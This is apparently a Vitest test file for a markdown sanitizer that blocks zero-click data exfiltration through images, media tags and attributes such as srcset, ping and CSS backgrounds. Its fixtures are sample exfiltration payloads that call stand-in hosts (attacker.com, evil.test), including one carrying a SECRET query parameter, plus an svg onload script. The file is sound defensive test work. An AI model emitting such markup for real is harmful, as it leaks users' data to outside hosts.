// @vitest-environment jsdom
import { describe, expect, it } from 'vitest';
import { sanitizeUIMarkdown } from './UIMarkdownViewer.js';

describe('UIMarkdownViewer — zero-click markdown image exfiltration defense', () => {
  it('renders ZERO <img> tags for external markdown images by default and converts them to links', () => {
    const html = sanitizeUIMarkdown('![tracker](https://attacker.com/?d=SECRET)');
    expect(html.toLowerCase()).not.toContain('<img');
    expect(html).toContain('href="https://attacker.com/?d=SECRET"');
    expect(html).toContain('rel="noopener noreferrer"');
    expect(html).toContain('[Image: tracker]');
  });

  it('renders ZERO <img> tags for raw HTML external <img> tags by default', () => {
    const html = sanitizeUIMarkdown('<img src="https://attacker.com/leak?x=1" alt="raw" />');
    expect(html.toLowerCase()).not.toContain('<img');
    expect(html).toContain('href="https://attacker.com/leak?x=1"');
    expect(html).toContain('[Image: raw]');
  });

  it('preserves same-origin images with referrerpolicy="no-referrer"', () => {
    const html = sanitizeUIMarkdown('![logo](/assets/logo.png)');
    expect(html).toContain('<img');
    expect(html).toContain('src="/assets/logo.png"');
    expect(html).toContain('referrerpolicy="no-referrer"');
  });

  it('allows external images only when allowExternalImages is true with no-referrer', () => {
    const html = sanitizeUIMarkdown('![ext](https://cdn.example.com/a.png)', true);
    expect(html).toContain('<img');
    expect(html).toContain('src="https://cdn.example.com/a.png"');
    expect(html).toContain('referrerpolicy="no-referrer"');
  });

  it('strips dangerous tags (svg, math, iframe, object, embed, form, input, style)', () => {
    const html = sanitizeUIMarkdown(
      '<svg onload="alert(1)"></svg><math></math><iframe src="https://evil.test"></iframe><style>body{display:none}</style><form><input /></form><object></object><embed />safe',
    );
    for (const tag of ['<svg', '<math', '<iframe', '<object', '<embed', '<form', '<input', '<style']) {
      expect(html.toLowerCase()).not.toContain(tag);
    }
    expect(html).toContain('safe');
  });

  it('strips media tags and exfiltration attributes (style, srcset, poster, ping, background)', () => {
    const html = sanitizeUIMarkdown(
      '<video poster="https://evil.test/p.png"><source src="https://evil.test/v.mp4" /><track src="https://evil.test/t.vtt" /></video>' +
      '<audio src="https://evil.test/a.mp3"></audio>' +
      '<picture><source srcset="https://evil.test/s.png" /></picture>' +
      '<div style="background:url(https://evil.test/css)" background="https://evil.test/bg">x</div>' +
      '<a href="https://example.com" ping="https://evil.test/ping">link</a>',
    );
    for (const forbidden of ['<video', '<audio', '<source', '<track', '<picture', 'srcset=', 'poster=', 'ping=', 'background=', 'style=']) {
      expect(html.toLowerCase()).not.toContain(forbidden);
    }
    expect(html).not.toContain('evil.test');
    expect(html).toContain('link');
  });
});
